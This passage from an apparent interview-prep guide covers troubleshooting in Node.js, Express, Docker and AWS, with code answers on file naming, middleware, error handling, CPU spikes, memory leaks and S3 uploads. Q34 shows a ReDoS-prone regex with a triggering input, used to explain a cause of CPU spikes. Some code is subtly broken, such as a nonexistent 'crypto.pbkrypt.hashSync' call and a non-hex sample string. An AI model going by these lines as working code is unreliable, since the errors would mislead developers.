// - Move old logs to Infrequent Access after 30 days
```

---

<a id="q29-how-will-you-generate-unique-file-names"></a>
### Q29. How will you generate unique file names?

> **📖 Definition:** Unique file names prevent overwriting and collisions. Use UUIDs or timestamps plus a random string, and never trust the user's original name.
>
> **🏢 Real-time Example:** Two users upload `photo.jpg`. Without unique names, the second overwrites the first. Using `uuid()` gives `a1b2c3-....jpg` for each, and the original name is stored in the DB.

**Answer:**

```javascript
const crypto = require('crypto');
const path = require('path');
const { v4: uuidv4 } = require('uuid');

// Method 1: UUID (Recommended - guaranteed unique)
function generateFilename(originalName) {
  const ext = path.extname(originalName).toLowerCase();
  return `${uuidv4()}${ext}`;
  // Output: "550e8400-e29b-41d4-a716-446655440000.jpg"
}

// Method 2: Timestamp + Random (Good for sorted listing)
function generateFilename(originalName) {
  const ext = path.extname(originalName).toLowerCase();
  const timestamp = Date.now();
  const random = crypto.randomBytes(8).toString('hex');
  return `${timestamp}_${random}${ext}`;
  // Output: "1690000000000_a1b2c3d4e5f6g7h8.jpg"
}

// Method 3: Content Hash (Deduplication - same content = same name)
function generateFilename(buffer, originalName) {
  const ext = path.extname(originalName).toLowerCase();
  const hash = crypto.createHash('sha256').update(buffer).digest('hex');
  return `${hash}${ext}`;
  // Same file always gets same name = no duplicates in storage
}

// Method 4: Structured path with user context
function generateFilePath(userId, originalName, type = 'images') {
  const ext = path.extname(originalName).toLowerCase();
  const date = new Date();
  const year = date.getFullYear();
  const month = String(date.getMonth() + 1).padStart(2, '0');
  
  return `${type}/${year}/${month}/${userId}/${uuidv4()}${ext}`;
  // Output: "images/2024/03/user123/uuid.jpg"
  // Benefits: organized, easy to find by user/date, no conflicts
}
```

---

<a id="scenario-6-expressjs"></a>
## Scenario 6: Express.js

<a id="q30-middleware-is-not-getting-executed-how-will-you-debug-it"></a>
### Q30. Middleware is not getting executed. How will you debug it?

> **📖 Definition:** Middleware are functions that run in order between request and response. They run only if registered before the route and if the previous one calls `next()`.
>
> **🏢 Real-time Example:** An auth middleware registered after the routes never runs, so protected data is exposed. Moving `app.use(auth)` above the routes fixes it.

**Answer:**

```javascript
// Common reasons middleware doesn't execute:

// 1. ORDER MATTERS! Middleware must be defined BEFORE routes
// BAD:
app.get('/api/users', getUsers); // Route defined first
app.use(authMiddleware); // Middleware defined after - won't apply to above route!

// GOOD:
app.use(authMiddleware); // Middleware first
app.get('/api/users', getUsers); // Then routes

// 2. Missing next() call
// BAD:
const logMiddleware = (req, res, next) => {
  console.log(`${req.method} ${req.url}`);
  // Forgot next()! Request hangs here forever
};

// GOOD:
const logMiddleware = (req, res, next) => {
  console.log(`${req.method} ${req.url}`);
  next(); // Pass control to next middleware/route
};

// 3. Error in middleware that's not caught
// BAD:
const authMiddleware = (req, res, next) => {
  const decoded = jwt.verify(token, secret); // Throws if invalid!
  req.user = decoded;
  next();
};

// GOOD:
const authMiddleware = (req, res, next) => {
  try {
    const decoded = jwt.verify(token, secret);
    req.user = decoded;
    next();
  } catch (error) {
    next(error); // Pass error to error handler
  }
};

// 4. Route-specific middleware applied to wrong path
// This middleware only applies to /api/admin routes:
app.use('/api/admin', adminMiddleware);
// But your request goes to /api/users - middleware won't fire!

// 5. Debug technique: Add logging to trace flow
app.use((req, res, next) => { console.log('MW 1: Global'); next(); });
app.use('/api', (req, res, next) => { console.log('MW 2: /api'); next(); });
app.use('/api/admin', (req, res, next) => { console.log('MW 3: /api/admin'); next(); });
app.get('/api/admin/users', (req, res) => { console.log('Handler reached'); });
```

---

<a id="q31-a-request-never-reaches-the-controller-what-could-be-wrong"></a>
### Q31. A request never reaches the controller. What could be wrong?

> **📖 Definition:** A request can fail to reach a controller because of wrong route path or method, middleware not calling `next()`, route order, or body-parser/CORS issues.
>
> **🏢 Real-time Example:** A POST `/api/users` returns 404 because the router is mounted at `/api/user`. Or `express.json()` is missing so `req.body` is undefined and validation rejects it.

**Answer:**

```javascript
// Checklist to debug:

// 1. Route path mismatch
// Request: GET /api/products/123
// Route defined as: app.get('/api/product/:id') // Missing 's' in products!

// 2. HTTP method mismatch
// Request: POST /api/users
// Route: app.get('/api/users', handler); // GET instead of POST!

// 3. Middleware blocking the request
app.use(authMiddleware); // If auth fails, returns 401, never reaches controller

// 4. Body parser not configured
// Request has JSON body but Express can't parse it
app.use(express.json()); // Must be added before routes!

// 5. Route order - earlier route catches it
app.get('/api/users/:id', getUserById); // '/api/users/profile' matches :id = 'profile'
app.get('/api/users/profile', getProfile); // Never reached!

// FIX: Put specific routes before parametric ones
app.get('/api/users/profile', getProfile); // Specific first
app.get('/api/users/:id', getUserById);    // Parametric after

// 6. Router not mounted
const userRouter = express.Router();
userRouter.get('/', getUsers);
// Forgot: app.use('/api/users', userRouter);

// 7. Debug with a catch-all
app.use('*', (req, res) => {
  console.log(`No route matched: ${req.method} ${req.originalUrl}`);
  res.status(404).json({ message: 'Route not found' });
});
```

---

<a id="q32-api-always-returns-500-internal-server-error-how-will-you-debug-it"></a>
### Q32. API always returns 500 Internal Server Error. How will you debug it?

> **📖 Definition:** A 500 error means an unhandled server-side exception. Debug via logs, stack trace, reproducing the request and checking DB/env/third-party failures.
>
> **🏢 Real-time Example:** After a deployment every request returns 500. Logs show `Cannot read property 'x' of undefined` because a new environment variable `JWT_SECRET` was not set on the server.

**Answer:**

```javascript
// 1. Check error handler - it might be swallowing real errors
// BAD:
app.use((err, req, res, next) => {
  res.status(500).json({ message: 'Server error' }); // No logging!
});

// GOOD:
app.use((err, req, res, next) => {
  console.error('ERROR:', {
    message: err.message,
    stack: err.stack,
    url: req.originalUrl,
    method: req.method,
    body: req.body,
    user: req.user?.id
  });
  
  res.status(err.statusCode || 500).json({
    message: process.env.NODE_ENV === 'development' ? err.message : 'Server error',
    ...(process.env.NODE_ENV === 'development' && { stack: err.stack })
  });
});

// 2. Wrap async handlers (unhandled promise rejections cause 500)
// BAD:
app.get('/api/users', async (req, res) => {
  const users = await User.find(); // If this throws, no error handling!
  res.json(users);
});

// GOOD: Async wrapper
const asyncHandler = (fn) => (req, res, next) => {
  Promise.resolve(fn(req, res, next)).catch(next);
};

app.get('/api/users', asyncHandler(async (req, res) => {
  const users = await User.find();
  res.json(users);
}));

// Or use express-async-errors package:
require('express-async-errors'); // Just import - auto-wraps async routes

// 3. Common causes of 500:
// - Database connection failed
// - Environment variable undefined (process.env.SECRET is undefined)
// - TypeError: Cannot read property 'x' of null
// - JSON.parse() on invalid JSON

// 4. Add request-level logging
const morgan = require('morgan');
app.use(morgan('dev')); // Logs: GET /api/users 500 25ms
```

---

<a id="q33-how-do-you-implement-centralized-error-handling"></a>
### Q33. How do you implement centralized error handling?

> **📖 Definition:** Centralized error handling uses one Express error middleware `(err, req, res, next)` so all errors are formatted and logged consistently.
>
> **🏢 Real-time Example:** Instead of try/catch with `res.status(500)` in 50 controllers, controllers call `next(err)` or throw, and one handler returns `{ success: false, message }` with the right status code.

**Answer:**

```javascript
// 1. Create custom error class
class AppError extends Error {
  constructor(message, statusCode) {
    super(message);
    this.statusCode = statusCode;
    this.isOperational = true; // Distinguishes from programming errors
    Error.captureStackTrace(this, this.constructor);
  }
}

class NotFoundError extends AppError {
  constructor(resource = 'Resource') {
    super(`${resource} not found`, 404);
  }
}

class ValidationError extends AppError {
  constructor(message) {
    super(message, 400);
  }
}

class UnauthorizedError extends AppError {
  constructor(message = 'Not authenticated') {
    super(message, 401);
  }
}

// 2. Use in controllers
const getUser = asyncHandler(async (req, res) => {
  const user = await User.findById(req.params.id);
  if (!user) throw new NotFoundError('User');
  res.json(user);
});

const createUser = asyncHandler(async (req, res) => {
  const { email, password } = req.body;
  if (!email || !password) throw new ValidationError('Email and password required');
  
  const user = await User.create({ email, password });
  res.status(201).json(user);
});

// 3. Global error handler middleware (MUST have 4 parameters)
const errorHandler = (err, req, res, next) => {
  // Log error
  console.error(`[${new Date().toISOString()}] ${err.message}`, {
    url: req.originalUrl,
    method: req.method,
    stack: err.stack
  });
  
  // Mongoose validation error
  if (err.name === 'ValidationError') {
    const messages = Object.values(err.errors).map(e => e.message);
    return res.status(400).json({ message: 'Validation Error', errors: messages });
  }
  
  // Mongoose duplicate key
  if (err.code === 11000) {
    const field = Object.keys(err.keyValue)[0];
    return res.status(409).json({ message: `${field} already exists` });
  }
  
  // JWT errors
  if (err.name === 'JsonWebTokenError') {
    return res.status(401).json({ message: 'Invalid token' });
  }
  
  if (err.name === 'TokenExpiredError') {
    return res.status(401).json({ message: 'Token expired' });
  }
  
  // Operational errors (expected)
  if (err.isOperational) {
    return res.status(err.statusCode).json({ message: err.message });
  }
  
  // Programming errors (unexpected) - don't leak details
  res.status(500).json({ message: 'Something went wrong' });
};

// 4. Register error handler LAST
app.use('/api/users', userRoutes);
app.use('/api/products', productRoutes);
app.use(errorHandler); // Must be after all routes

// 5. Handle unhandled rejections and exceptions
process.on('unhandledRejection', (reason) => {
  console.error('Unhandled Rejection:', reason);
  // Graceful shutdown
  server.close(() => process.exit(1));
});

process.on('uncaughtException', (error) => {
  console.error('Uncaught Exception:', error);
  process.exit(1);
});
```

---

<a id="scenario-7-nodejs"></a>
## Scenario 7: Node.js

<a id="q34-server-cpu-suddenly-reaches-100-how-will-you-investigate"></a>
### Q34. Server CPU suddenly reaches 100%. How will you investigate?

> **📖 Definition:** CPU spikes in Node.js come from blocking code, infinite loops, heavy regex, large JSON parsing or traffic surges. Profile to find the hot function.
>
> **🏢 Real-time Example:** At 3 PM the server hits 100% CPU. A flame graph shows a regex used in email validation with catastrophic backtracking (ReDoS) being hit by bot traffic.

**Answer:**

```javascript
// 1. Immediate diagnosis
// Check with: top, htop, or process.cpuUsage()

// 2. Common causes:
// a) Infinite loop
while (true) { /* something wrong */ }

// b) Complex regex (ReDoS - Regular Expression Denial of Service)
const evilRegex = /^(a+)+$/; // Catastrophic backtracking
"aaaaaaaaaaaaaaaaaaaaaaaab".match(evilRegex); // Hangs!

// c) Synchronous heavy operations
const data = JSON.parse(fs.readFileSync('huge-file.json')); // Blocks!
crypto.pbkrypt.hashSync(password, 20); // Very high rounds

// d) Tight event loop with no I/O
setImmediate(function recursive() { /* heavy work */ setImmediate(recursive); });

// 3. Profiling in production
// Using --prof flag
// node --prof server.js
// Then: node --prof-process isolate-*.log > profile.txt

// Using clinic.js
// npx clinic flame -- node server.js
// Generates flame graph showing where CPU time is spent

// 4. Real-time monitoring
setInterval(() => {
  const usage = process.cpuUsage();
  const uptime = process.uptime();
  console.log(`CPU: user=${usage.user/1000}ms, system=${usage.system/1000}ms`);
  console.log(`Event Loop Lag: ${getEventLoopLag()}ms`);
}, 5000);

// 5. Fix: Offload CPU-heavy work
const { Worker, isMainThread, workerData } = require('worker_threads');

if (isMainThread) {
  app.get('/api/heavy-computation', (req, res) => {
    const worker = new Worker(__filename, { workerData: req.query });
    worker.on('message', (result) => res.json(result));
    worker.on('error', (err) => res.status(500).json({ error: err.message }));
  });
} else {
  // Worker thread - doesn't block main event loop
  const result = performHeavyCalculation(workerData);
  parentPort.postMessage(result);
}

// 6. PM2 cluster mode - distribute load across CPU cores
// pm2 start server.js -i max
```

---

<a id="q35-nodejs-server-crashes-every-few-hours-what-will-you-check-first"></a>
### Q35. Node.js server crashes every few hours. What will you check first?

> **📖 Definition:** Crashes are usually caused by uncaught exceptions, unhandled promise rejections, out-of-memory, or DB connection failures. Use a process manager and logs.
>
> **🏢 Real-time Example:** A server restarts every 6 hours. Logs show `Unhandled Promise Rejection` from a DB call without `catch`, and memory growth ends in OOM. PM2 restarts it, but the root cause must be fixed.

**Answer:**

```javascript
// 1. Check logs for the crash reason
// PM2: pm2 logs
// Docker: docker logs container_name
// Systemd: journalctl -u myapp

// 2. Common crash causes:

// a) Memory leak → OOM Kill
// Check: process.memoryUsage().heapUsed
// Fix: Find and fix leaks (see Q36)

// b) Unhandled promise rejections (Node 15+ crashes on these)
process.on('unhandledRejection', (reason, promise) => {
  console.error('Unhandled Rejection at:', promise, 'reason:', reason);
  // Log and gracefully shutdown instead of crashing
});

// c) Uncaught exceptions
process.on('uncaughtException', (error) => {
  console.error('Uncaught Exception:', error);
  // Graceful shutdown
  gracefulShutdown();
});

async function gracefulShutdown() {
  console.log('Shutting down gracefully...');
  server.close(() => {
    mongoose.connection.close();
    process.exit(1);
  });
  // Force exit if graceful shutdown takes too long
  setTimeout(() => process.exit(1), 10000);
}

// d) Database connection drops
mongoose.connection.on('disconnected', () => {
  console.error('MongoDB disconnected! Attempting reconnect...');
});
mongoose.connection.on('error', (err) => {
  console.error('MongoDB error:', err);
});

// e) File descriptor leak
const { execSync } = require('child_process');
// Check open file descriptors: lsof -p <pid> | wc -l

// 3. Use PM2 for auto-restart
// pm2 start server.js --max-memory-restart 500M
// pm2 start server.js --max-restarts 10

// 4. Add health check endpoint
app.get('/health', (req, res) => {
  const health = {
    uptime: process.uptime(),
    memory: process.memoryUsage(),
    status: 'OK',
    timestamp: new Date()
  };
  res.json(health);
});
```

---

<a id="q36-the-application-has-a-memory-leak-how-will-you-identify-it"></a>
### Q36. The application has a memory leak. How will you identify it?

> **📖 Definition:** Finding memory leaks: watch heap usage over time, take heap snapshots at intervals and compare them to see which objects keep growing.
>
> **🏢 Real-time Example:** Memory grows 50 MB per hour. Two Chrome DevTools heap snapshots show thousands of retained `Socket` objects because event listeners were never removed.

**Answer:**

```javascript
// 1. Monitor memory over time
setInterval(() => {
  const { heapUsed, heapTotal, rss } = process.memoryUsage();
  console.log(`Heap: ${Math.round(heapUsed / 1024 / 1024)}MB / ${Math.round(heapTotal / 1024 / 1024)}MB | RSS: ${Math.round(rss / 1024 / 1024)}MB`);
  // If heapUsed keeps growing without dropping → LEAK
}, 10000);

// 2. Take heap snapshots
const v8 = require('v8');

app.get('/debug/heap-snapshot', (req, res) => {
  const filename = `/tmp/heap-${Date.now()}.heapsnapshot`;
  v8.writeHeapSnapshot(filename);
  res.json({ file: filename });
  // Download and load in Chrome DevTools → Memory tab
});

// 3. Common leak patterns:

// a) Growing arrays/maps
const cache = {}; // Never cleared!
app.get('/api/data/:id', (req, res) => {
  cache[req.params.id] = expensiveComputation(); // Grows forever
});
// Fix: Use LRU cache with max size
const LRU = require('lru-cache');
const cache = new LRU({ max: 500, ttl: 1000 * 60 * 5 });

// b) Event listeners accumulating
function handleConnection(socket) {
  eventEmitter.on('broadcast', (msg) => socket.send(msg));
  // If called many times without cleanup → leak
}
// Fix:
function handleConnection(socket) {
  const handler = (msg) => socket.send(msg);
  eventEmitter.on('broadcast', handler);
  socket.on('close', () => eventEmitter.removeListener('broadcast', handler));
}

// c) Closures holding large objects
function processData() {
  const hugeData = loadLargeDataset(); // 100MB
  return () => hugeData.length; // Closure keeps hugeData alive
}

// d) Unreleased database connections
// Always close cursors and sessions

// 4. Tools for leak detection:
// - Chrome DevTools (attach to Node with --inspect)
// - clinic.js heapprofile
// - memwatch-next package
const memwatch = require('@airbnb/node-memwatch');
memwatch.on('leak', (info) => {
  console.error('Memory leak detected:', info);
});
```

---

<a id="q37-a-long-running-calculation-blocks-all-requests-how-would-you-solve-this"></a>
### Q37. A long-running calculation blocks all requests. How would you solve this?

> **📖 Definition:** Node.js runs JS on one thread. CPU-heavy work blocks the event loop. Solve it with Worker Threads, child processes or a background job queue (Bull/BullMQ).
>
> **🏢 Real-time Example:** An Excel export API loops over 1M rows and freezes the server for 20 seconds. Moving it to a BullMQ job returns 'We will email you the file' immediately.

**Answer:**

```javascript
// Problem: Node.js is single-threaded. CPU-bound tasks block the event loop.
// While calculating, ALL other requests wait!

app.get('/api/report', (req, res) => {
  // This blocks for 10 seconds - all other users wait!
  const result = calculateComplexReport(); // CPU-intensive
  res.json(result);
});

// Solution 1: Worker Threads (best for CPU-bound tasks)
// worker.js
const { parentPort, workerData } = require('worker_threads');
const result = calculateComplexReport(workerData);
parentPort.postMessage(result);

// server.js
const { Worker } = require('worker_threads');

app.get('/api/report', (req, res) => {
  const worker = new Worker('./worker.js', {
    workerData: { userId: req.user.id, dateRange: req.query.range }
  });
  
  worker.on('message', (result) => res.json(result));
  worker.on('error', (err) => res.status(500).json({ error: err.message }));
  worker.on('exit', (code) => {
    if (code !== 0) res.status(500).json({ error: `Worker exited with code ${code}` });
  });
});

// Solution 2: Break work into chunks (setImmediate)
function processInChunks(data, chunkSize = 1000) {
  return new Promise((resolve) => {
    let index = 0;
    const results = [];
    
    function processChunk() {
      const end = Math.min(index + chunkSize, data.length);
      for (; index < end; index++) {
        results.push(heavyCalculation(data[index]));
      }
      
      if (index < data.length) {
        setImmediate(processChunk); // Yields to event loop between chunks
      } else {
        resolve(results);
      }
    }
    
    processChunk();
  });
}

// Solution 3: Job Queue (for background processing)
const Queue = require('bull');
const reportQueue = new Queue('reports', redisUrl);

app.post('/api/report', async (req, res) => {
  const job = await reportQueue.add({
    userId: req.user.id,
    params: req.body
  });
  res.json({ jobId: job.id, status: 'processing' });
});

app.get('/api/report/status/:jobId', async (req, res) => {
  const job = await reportQueue.getJob(req.params.jobId);
  res.json({ status: await job.getState(), result: job.returnvalue });
});

reportQueue.process(async (job) => {
  return await calculateComplexReport(job.data);
});

// Solution 4: Child Process (for complete isolation)
const { fork } = require('child_process');

app.get('/api/report', (req, res) => {
  const child = fork('./heavy-task.js');
  child.send({ userId: req.user.id });
  child.on('message', (result) => { res.json(result); child.kill(); });
});
```

---

<a id="q38-a-third-party-api-is-taking-30-seconds-to-respond-how-will-you-protect-your-application"></a>
### Q38. A third-party API is taking 30 seconds to respond. How will you protect your application?

> **📖 Definition:** Protect against slow dependencies with timeouts, retries with backoff, circuit breakers, caching and fallbacks.
>
> **🏢 Real-time Example:** A payment gateway takes 30s to respond. With a 5s timeout and a circuit breaker, your checkout fails fast with a friendly message instead of piling up hanging requests.

**Answer:**

```javascript
// Problem: Your server waits 30s, holding connection open, blocking resources

// Solution 1: Timeout
const axios = require('axios');

async function callExternalAPI(data) {
  try {
    const response = await axios.post('https://third-party.com/api', data, {
      timeout: 5000 // 5 second timeout - fail fast!
    });
    return response.data;
  } catch (error) {
    if (error.code === 'ECONNABORTED') {
      throw new Error('External API timed out');
    }
    throw error;
  }
}

// Solution 2: Circuit Breaker Pattern
const CircuitBreaker = require('opossum');

const options = {
  timeout: 5000,        // Trip if call takes > 5s
  errorThresholdPercentage: 50, // Trip if 50% of calls fail
  resetTimeout: 30000   // Try again after 30s
};

const breaker = new CircuitBreaker(callExternalAPI, options);

breaker.on('open', () => console.warn('Circuit OPEN - external API failing'));
breaker.on('halfOpen', () => console.log('Circuit half-open - testing...'));
breaker.on('close', () => console.log('Circuit CLOSED - external API recovered'));

// Fallback when circuit is open
breaker.fallback(() => ({ message: 'Service temporarily unavailable', cached: getCachedData() }));

app.get('/api/data', async (req, res) => {
  const result = await breaker.fire(req.query);
  res.json(result);
});

// Solution 3: Async processing (don't wait for response)
app.post('/api/send-notification', async (req, res) => {
  // Don't wait for email service
  notificationQueue.add({ type: 'email', data: req.body });
  res.json({ message: 'Notification queued' });
});

// Solution 4: Retry with exponential backoff
async function callWithRetry(fn, maxRetries = 3) {
  for (let i = 0; i < maxRetries; i++) {
    try {
      return await fn();
    } catch (error) {
      if (i === maxRetries - 1) throw error;
      const delay = Math.pow(2, i) * 1000; // 1s, 2s, 4s
      await new Promise(resolve => setTimeout(resolve, delay));
    }
  }
}

// Solution 5: Cache external API responses
async function getExternalData(key) {
  const cached = await redis.get(`external:${key}`);
  if (cached) return JSON.parse(cached);
  
  const data = await callWithRetry(() => callExternalAPI(key));
  await redis.setEx(`external:${key}`, 300, JSON.stringify(data)); // Cache 5 min
  return data;
}
```

---

<a id="scenario-8-docker"></a>
## Scenario 8: Docker

<a id="q39-docker-container-starts-and-exits-immediately-what-are-the-possible-reasons"></a>
### Q39. Docker container starts and exits immediately. What are the possible reasons?

> **📖 Definition:** A container lives only as long as its main process. If the process finishes or crashes, the container exits.
>
> **🏢 Real-time Example:** A Dockerfile runs `CMD ["npm", "start"]` but `package.json` has no start script, or the app crashes due to a missing env variable. `docker logs <id>` shows the cause.

**Answer:**

```bash
# 1. Check exit code and logs
docker logs <container_id>
docker inspect <container_id> --format='{{.State.ExitCode}}'

# Exit codes:
# 0 = Normal exit (process completed)
# 1 = Application error
# 137 = OOM killed (out of memory)
# 139 = Segmentation fault
```

**Common causes:**

```dockerfile
# Cause 1: CMD/ENTRYPOINT not keeping process running
# BAD Dockerfile:
CMD ["echo", "Hello"]  # Prints and exits immediately

# GOOD:
CMD ["node", "server.js"]  # Long-running process

# Cause 2: Application crashes on start
# Missing environment variables, can't connect to DB, port already in use
# Fix: Check logs, ensure all env vars are set

# Cause 3: Wrong working directory
WORKDIR /app
COPY . .
CMD ["node", "server.js"]  # server.js not in /app?

# Cause 4: Dependencies not installed
# Forgot to run npm install in Dockerfile
COPY package*.json ./
RUN npm ci --only=production  # Must install before running!
COPY . .

# Cause 5: Port mismatch
EXPOSE 5000
# But app listens on 3000 internally

# Debugging:
docker run -it <image> /bin/sh  # Get shell inside container
docker run -it <image> node -e "console.log(process.env)"  # Check env
```

```dockerfile
# Proper Dockerfile for Node.js:
FROM node:18-alpine
WORKDIR /app
COPY package*.json ./
RUN npm ci --only=production
COPY . .
EXPOSE 5000
HEALTHCHECK --interval=30s --timeout=3s CMD wget --spider http://localhost:5000/health || exit 1
CMD ["node", "server.js"]
```

---

<a id="q40-container-works-locally-but-not-on-the-server-how-will-you-debug-it"></a>
### Q40. Container works locally but not on the server. How will you debug it?

> **📖 Definition:** 'Works on my machine' issues come from differences in environment: architecture, env vars, ports, network, volumes, image versions.
>
> **🏢 Real-time Example:** The image built on an M1 Mac (arm64) fails on an amd64 Linux server. Building with `--platform linux/amd64` fixes it.

**Answer:**

```bash
# 1. Check if images are identical
docker images  # Compare image ID, tag, size

# 2. Check environment variables
docker exec <container> env
# Local might have .env file, server might not

# 3. Check network
docker network ls
docker exec <container> ping database-host
# DNS resolution, firewall rules, security groups

# 4. Check resources
docker stats <container>
# Server might have less memory/CPU than local machine

# 5. Check volumes and file permissions
docker exec <container> ls -la /app
# Files might have different permissions on Linux vs Mac/Windows

# 6. Check Docker version differences
docker version
docker info
```

**Common differences:**

| Factor | Local | Server |
|--------|-------|--------|
| OS | macOS/Windows | Linux |
| Architecture | arm64 (M1) | amd64 |
| Network | bridge/host | overlay/custom |
| Storage | fast SSD | network volume |
| Environment | .env file | Secrets manager |
| Ports | All available | Firewall restricted |

```javascript
// Fix: Use docker-compose for consistent environments
// docker-compose.yml
version: '3.8'
services:
  app:
    build: .
    ports:
      - "5000:5000"
    environment:
      - MONGO_URI=mongodb://mongo:27017/mydb
      - JWT_SECRET=${JWT_SECRET}
      - NODE_ENV=production
    depends_on:
      - mongo
    restart: unless-stopped
    
  mongo:
    image: mongo:6
    volumes:
      - mongo_data:/data/db
    
volumes:
  mongo_data:
```

---

<a id="q41-environment-variables-are-missing-inside-the-container-what-will-you-check"></a>
### Q41. Environment variables are missing inside the container. What will you check?

> **📖 Definition:** Env variables must be passed explicitly into the container with `-e`, `--env-file`, compose `environment`, or orchestrator secrets. `.env` files are not auto-copied.
>
> **🏢 Real-time Example:** The app works locally but in Docker `MONGO_URI` is undefined because `.dockerignore` excludes `.env`. Passing `--env-file .env` at run time fixes it.

**Answer:**

```bash
# 1. Verify env vars are actually set
docker exec <container> printenv
docker exec <container> node -e "console.log(process.env)"

# 2. Check how they're being passed:

# Method A: docker run -e
docker run -e MONGO_URI=mongodb://... -e JWT_SECRET=mysecret myapp

# Method B: .env file
docker run --env-file .env myapp

# Method C: docker-compose.yml
# environment:
#   - MONGO_URI=mongodb://...
# OR
# env_file:
#   - .env

# 3. Common mistakes:

# a) .env file in .dockerignore
# Check .dockerignore - if .env is listed, it won't be copied to image!
# But wait: .env SHOULD be in .dockerignore for security!
# Solution: Pass env vars at runtime, not build time

# b) ARG vs ENV in Dockerfile
# ARG is only available during build
# ENV is available at runtime
ARG DB_HOST        # Only during: docker build --build-arg DB_HOST=...
ENV NODE_ENV=production  # Available when container runs

# c) Variable expansion not working
# BAD in docker-compose:
# environment:
#   - MONGO_URI=$MONGO_URI  # Host's env var might not exist on server

# GOOD: Use explicit values or .env file
# env_file:
#   - .env.production

# d) Multi-stage build losing env vars
FROM node:18 AS builder
ENV NODE_ENV=production

FROM node:18-alpine AS runtime
# ENV from builder stage is NOT inherited!
ENV NODE_ENV=production  # Must declare again

# 4. For secrets in production, use:
# - Docker secrets (Swarm)
# - AWS Secrets Manager
# - Kubernetes secrets
# - Vault by HashiCorp
```

---

<a id="scenario-9-aws"></a>
## Scenario 9: AWS

<a id="q42-ec2-instance-is-running-but-the-application-is-not-accessible-what-will-you-check"></a>
### Q42. EC2 instance is running but the application is not accessible. What will you check?

> **📖 Definition:** EC2 reachability depends on security group rules, NACLs, the app listening on 0.0.0.0, the correct port, public IP/route and firewall.
>
> **🏢 Real-time Example:** Your Node app runs on port 5000 on EC2 but the browser times out. The security group only allows ports 22 and 80. Adding an inbound rule for the app port (or using Nginx on 80) fixes it.

**Answer:**

```
Checklist (in order):

1. Security Group (most common issue!)
   - Inbound rules: Is port 80/443/5000 open?
   - Source: Is it 0.0.0.0/0 (all) or restricted to specific IPs?
   
2. Application is actually running?
   ssh into instance:
   $ ps aux | grep node
   $ curl http://localhost:5000/health  (test locally on instance)
   
3. Application listening on correct interface
   // BAD: app.listen(5000, '127.0.0.1')  → Only accepts localhost
   // GOOD: app.listen(5000, '0.0.0.0')   → Accepts all interfaces
   
4. Network ACL (subnet-level firewall)
   - Check both inbound AND outbound rules
   
5. Elastic IP / Public IP assigned?
   - Instance might only have private IP
   
6. Route Table
   - Subnet has route to Internet Gateway?
   
7. Instance is in public subnet?
   - Private subnet = no direct internet access
   
8. Nginx/reverse proxy running?
   $ systemctl status nginx
   $ nginx -t  (test config)
   
9. DNS pointing to correct IP?
   $ nslookup yourdomain.com
   
10. SSL Certificate issues (if HTTPS)
    - Certificate expired?
    - Domain mismatch?
```

```bash
# Quick debugging commands on EC2:
sudo systemctl status myapp
sudo journalctl -u myapp -f
sudo netstat -tlnp | grep 5000
curl -v http://localhost:5000
telnet <public-ip> 5000  # From outside - tests connectivity
```

---

<a id="q43-users-cannot-upload-files-to-s3-what-are-the-possible-reasons"></a>
### Q43. Users cannot upload files to S3. What are the possible reasons?

> **📖 Definition:** S3 upload failures are usually IAM permissions, bucket policy, CORS, expired presigned URLs, wrong region or file size limits.
>
> **🏢 Real-time Example:** The browser upload fails with a CORS error. The S3 bucket's CORS configuration did not allow `PUT` from your frontend domain.

**Answer:**

```javascript
// 1. IAM Permissions (most common)
// EC2 instance role or user needs:
{
  "Effect": "Allow",
  "Action": ["s3:PutObject", "s3:GetObject"],
  "Resource": "arn:aws:s3:::my-bucket/*"
}

// 2. Bucket Policy blocking uploads
// Check bucket policy for deny rules

// 3. CORS configuration (for browser-direct uploads)
// S3 Bucket → Permissions → CORS:
[
  {
    "AllowedHeaders": ["*"],
    "AllowedMethods": ["PUT", "POST", "GET"],
    "AllowedOrigins": ["https://yourfrontend.com"],
    "ExposeHeaders": ["ETag"]
  }
]

// 4. Presigned URL expired
// Presigned URLs have expiry (usually 1 hour)
const url = s3.getSignedUrl('putObject', {
  Bucket: 'my-bucket',
  Key: 'file.jpg',
  Expires: 3600 // Check this value
});

// 5. File size exceeds limit
// S3 single PUT limit: 5GB
// For larger: use multipart upload

// 6. Bucket doesn't exist or wrong region
const s3 = new AWS.S3({ region: 'ap-south-1' }); // Must match bucket region

// 7. Network/VPC issues
// If app is in VPC, need VPC Endpoint for S3 or NAT Gateway

// 8. Encryption requirements
// Bucket might require KMS encryption
const params = {
  Bucket: 'my-bucket',
  Key: 'file.jpg',
  Body: fileBuffer,
  ServerSideEncryption: 'aws:kms', // Required if bucket enforces encryption
  SSEKMSKeyId: 'key-id'
};

// 9. Block Public Access settings
// Even if ACL is public, Block Public Access overrides it

// Debugging:
try {
  await s3.putObject(params).promise();
} catch (error) {
  console.error('S3 Error:', error.code, error.message);
  // AccessDenied → IAM/Bucket policy
  // NoSuchBucket → Wrong bucket name
  // InvalidAccessKeyId → Wrong credentials
}
```

---

<a id="q44-cloudwatch-shows-high-cpu-usage-how-will-you-proceed"></a>
### Q44. CloudWatch shows high CPU usage. How will you proceed?

> **📖 Definition:** High CPU in CloudWatch: identify the process, correlate with traffic or deployments, then optimize code, scale out via Auto Scaling or scale up.
>
> **🏢 Real-time Example:** During a sale, EC2 CPU is at 95%. Auto Scaling adds instances behind the load balancer, and later the team caches heavy queries to reduce CPU.

**Answer:**

```
Step-by-step approach:

1. Identify the timeframe
   - When did CPU spike start?
   - Is it consistent or periodic?
   - Correlate with deployments or traffic spikes

2. Check which process is consuming CPU
   $ ssh into instance
   $ top -c (shows processes sorted by CPU)
   $ ps aux --sort=-%cpu | head -20

3. Check if it's traffic-related
   - CloudWatch: Check RequestCount, NetworkIn/Out
   - If traffic increased → Scale horizontally (Auto Scaling Group)
   - If traffic is normal → Application issue

4. Application-level investigation
   - Enable Node.js profiling (--prof or clinic.js)
   - Check for infinite loops, regex issues, heavy computation
   - Review recent code deployments

5. Short-term fixes:
   - Vertical scaling: Increase instance size (t3.small → t3.medium)
   - Horizontal scaling: Add more instances behind load balancer
   - Restart the problematic process

6. Long-term fixes:
   - Optimize code (worker threads, caching)
   - Set up Auto Scaling:
     - Scale out when CPU > 70% for 5 minutes
     - Scale in when CPU < 30% for 10 minutes
   - Set up CloudWatch Alarms:
     - Alert when CPU > 80%
     - Alert when CPU > 90% (critical)
```

---

<a id="q45-application-becomes-unavailable-after-deployment-what-steps-will-you-take"></a>
### Q45. Application becomes unavailable after deployment. What steps will you take?

